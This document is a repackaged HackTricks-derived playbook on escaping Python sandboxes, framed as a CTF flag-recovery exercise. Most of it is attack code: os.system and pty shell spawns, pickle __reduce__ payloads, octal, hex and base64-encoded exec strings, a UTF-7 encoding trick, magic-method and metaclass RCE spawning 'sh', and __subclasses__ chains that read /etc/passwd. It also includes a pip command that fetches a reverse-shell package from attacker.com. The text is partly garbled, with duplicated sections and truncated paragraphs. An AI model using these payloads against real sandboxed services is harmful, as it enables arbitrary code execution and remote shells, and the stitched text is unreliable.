# Bypass Python sandboxes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A18D2596126BFAB8`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/python/bypass-python-sandboxes/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/bypass-python-sandboxes/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The first thing you need to know is if you can directly execute code with some already imported library, or if you could import any of these libraries: Remember that the _open_ and _read_ functions can be useful to read files inside the python sandbox and to write some code that you could execute to bypass the sandbox. {% hint style="danger" %} Python2 input() function allows executing python code before the program crashes. {% endhint %} Python try to load libraries from the current directory first (the following command will print where is python loading modules from): python3 -c 'import sys; print(sys.path)'

## Concept

The first thing you need to know is if you can directly execute code with some already imported library, or if you could import any of these libraries: Remember that the _open_ and _read_ functions can be useful to read files inside the python sandbox and to write some code that you could execute to bypass the sandbox. {% hint style="danger" %} Python2 input() function allows executing python code before the program crashes. {% endhint %} Python try to load libraries from the current directory first (the following command will print where is python loading modules from): python3 -c 'import sys; print(sys.path)'

## Objective

Reproduce the documented solution for Bypass Python sandboxes and recover the flag.

## Prerequisites

- Install: pip install http://attacker.com/Rerverse.tar.gz

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Command Execution Libraries
- Default packages
- Pip package
- Eval-ing python code

## Tools

python, strings, file

## Phases

### analysis: Command Execution Libraries

The first thing you need to know is if you can directly execute code with some already imported library, or if you could import any of these libraries: Remember that the _open_ and _read_ functions can be useful to read files inside the python sandbox and to write some code that you could execute to bypass the sandbox. {% hint style="danger" %} Python2 input() function allows executing python code before the program crashes. {% endhint %} Python try to load libraries from the current directory f

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls") 
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

### analysis: Default packages

You can find a list of pre-installed packages here: https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html\ Note that from a pickle you can make the python env import arbitrary libraries installed in the system.\ For example, the following pickle, when loaded, is going to import the pip library to use it: For more information about how pickle works check this: https://checkoway.net/musings/pickle/

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

### analysis: Pip package

Trick shared by @isHaacK If you have access to pip or pip.main() you can install an arbitrary package and obtain a reverse shell calling: You can download the package to create the reverse shell here. Please, note that before using it you should decompress it, change the setup.py, and put your IP for the reverse shell: {% file src="../../../.gitbook/assets/Reverse.tar (1).gz" %} {% hint style="info" %} This package is called Reverse. However, it was specially crafted so that when you exit the re

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

**Fallback:** when you exit the reverse shell the rest of the installation will fail, so you won't leave any extra python package installed on the server when you leave.

### analysis: Eval-ing python code

{% hint style="warning" %} Note that exec allows multiline strings and ";", but eval doesn't (check walrus operator) {% endhint %} If certain characters are forbidden you can use the hex/octal/B64 representation to bypass the restriction:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '', 'exec'))
```

### analysis: Eval-ing python code (command 2)

{% hint style="warning" %} Note that exec allows multiline strings and ";", but eval doesn't (check walrus operator) {% endhint %} If certain characters are forbidden you can use the hex/octal/B64 representation to bypass the restriction:

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### exploitation: Bypassing protections through encodings (UTF-7)

In this writeup UFT-7 is used to load and execute arbitrary python code inside an apparent sandbox: It is also possible to bypass it using other encodings, e.g. raw_unicode_escape and unicode_escape.

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

### exploitation: RCE with custom classes

You can modify some class methods (_by overwriting existing class methods or creating a new class_) to make them execute arbitrary code when triggered without calling them directly.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[]
    __add__ = exec #Triggered with obj + 

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k = 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

### analysis: Crating objects with [metaclasses](https://docs.python.org/3/reference/datamodel.html#metaclasses)

The key thing that metaclasses allow us to do is make an instance of a class, without calling the constructor directly, by creating a new class with the target class as a metaclass.

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type
    
class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

### analysis: Creating objects with exceptions

When an exception is triggered an object of the Exception is created without you needing to call the constructor directly (a trick from @\_nag0mez):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object

# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__
  
## You can also use the tricks from the previous section to get RCE with this object
```

### analysis: Builtins

Builtins functions of python2 Builtins functions of python3 If you can access the builtins object you can import libraries (notice that you could also use here other string representation shown in the last section):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### analysis: No Builtins

When you don't have builtins you are not going to be able to import anything nor even read or write files as all the global functions (like open, import, print...) aren't loaded.\ However, by default python imports a lot of modules in memory. These modules may seem benign, but some of them are also importing dangerous functionalities inside of them that can be accessed to gain even arbitrary code execution. In the following examples you can observe how to abuse some of this "benign" modules load

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering  in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering  in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is )
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is )
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

### analysis: Python3

Below there is a bigger function to find tens/hundreds of places were you can find the builtins.

**Expected:** # Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/python/bypass-python-sandboxes/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/bypass-python-sandboxes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
